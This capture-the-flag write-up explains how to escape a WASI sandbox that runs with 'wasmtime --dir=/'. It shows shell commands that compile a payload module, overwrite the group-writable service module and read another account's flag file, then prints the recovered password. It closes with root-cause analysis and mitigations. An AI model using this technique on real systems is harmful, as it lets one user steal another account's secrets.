# level05 — WASI filesystem escape through `wasmtime --dir=/`

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/level05/metaverse.wasm`, run by `metaverse.service` |
| **Entry point** | The module file is group-writable by `metaverse` |
| **Class** | Sandbox misconfiguration — preopened root filesystem exposed to a writable module |
| **Executed as** | `flag05` |
| **Credential recovered** | `viuaaale9huek52boumoomioc` (password for `level06`) |

The level05 README hint is:

```
The Metaverse runs on code. Code can be rewritten.
```

## 2. The service

```ini
# /etc/systemd/system/metaverse.service
[Service]
Type=oneshot
User=flag05
ExecStart=/usr/local/bin/wasmtime --dir=/ /opt/snowcrash/level05/metaverse.wasm
StandardOutput=journal
StandardError=journal

# /etc/systemd/system/metaverse.timer
[Timer]
OnBootSec=15s
OnUnitActiveSec=30s
AccuracySec=1s
```

Every 30 seconds a WebAssembly module is executed **as `flag05`** with
`--dir=/`:

```
drwxrwxr-x  root metaverse  /opt/snowcrash/level05/
-rw-rw-r--  root metaverse  /opt/snowcrash/level05/metaverse.wasm
uid=1006(level05) groups=...,986(metaverse),...
```

The module itself is **group-writable**, and `level05` is in the `metaverse`
group. Replacing the module is therefore enough to run arbitrary WASM as
`flag05`.

## 3. Why `--dir=/` is fatal

`wasmtime --dir=/` preopens the **entire root filesystem** as file descriptor
3 in the WASI capability set. WASI's model is that a module can only touch
paths under its preopened directories — but if that directory is `/`, the
model offers no confinement at all. The module can read any file the service
account can read, including `/home/flag05/.flag`.

Two details matter for the exploit to work:

1. **Paths are relative to the preopen.** With the preopen at `/`, the path
   must be `home/flag05/.flag`, never `/home/flag05/.flag`. An absolute path
   is rejected with `ENOTCAPABLE`.
2. **Argument order of `path_open`.** The full signature is

   ```
   path_open(fd, dirflags, path_ptr, path_len, oflags,
             rights_base(i64), rights_inheriting(i64), fdflags, fd_out_ptr)
   ```

   Mixing up `fdflags` and `fd_out_ptr` silently corrupts the call.

The module is written directly in WebAssembly text format; `wat2wasm` is
present on the machine, so no native toolchain is required.

## 4. The exploit

The payload (`resources/exploit.wat`) is a minimal WASI module that:

1. opens `home/flag05/.flag` read-only (`RIGHTS_FD_READ = 2`);
2. reads it into linear memory;
3. creates `tmp/f5` with `O_CREAT | O_TRUNC` (`oflags = 9`) and
   `RIGHTS_FD_WRITE = 64`;
4. writes the bytes read so far, so `/tmp/f5` ends up world-readable.

It also echoes the buffer to stdout (fd 1), so the flag can appear in
`journalctl -u metaverse.service` as a secondary channel.

Build and deployment:

```bash
# compile the WAT to a WASM module
wat2wasm /tmp/e.wat -o /tmp/e.wasm

# replace the service module (level05 is in group metaverse)
cp /tmp/e.wasm /opt/snowcrash/level05/metaverse.wasm

# wait for the next timer tick and read the result
sleep 35
cat /tmp/f5
```

## 5. Proof of execution

```
$ cat /tmp/f5
viuaaale9huek52boumoomioc
```

Verification: accepted as the SSH password for `level06`.

## 6. What did NOT apply

Published write-ups for older Snow Crash releases describe a `cron` job
reading `/var/mail/level05` and executing scripts from
`/opt/openarenaserver/`. Neither path exists on this VM:

```
$ cat /var/mail/level05
cat: /var/mail/level05: No such file or directory
$ ls /opt/openarenaserver/
ls: cannot access '/opt/openarenaserver/': No such file or directory
```

This release replaces that mechanism with a WASM runtime, which is why the
documented `cron` path fails here.

## 7. Root cause and mitigation

- **Root cause:** the WASI sandbox is only as tight as its preopened
  directories, and the service preopens `/`. Combined with a module file that
  is writable by a group containing unprivileged users, the service account's
  secrets are exposed on every timer tick.
- **Mitigation:** preopen only the directory the module needs
  (`--dir=/data/app`), never `/`; keep the module owned by `root` and outside
  group-writable directories; verify the module hash before execution; run the
  runtime under an account whose home contains nothing sensitive.
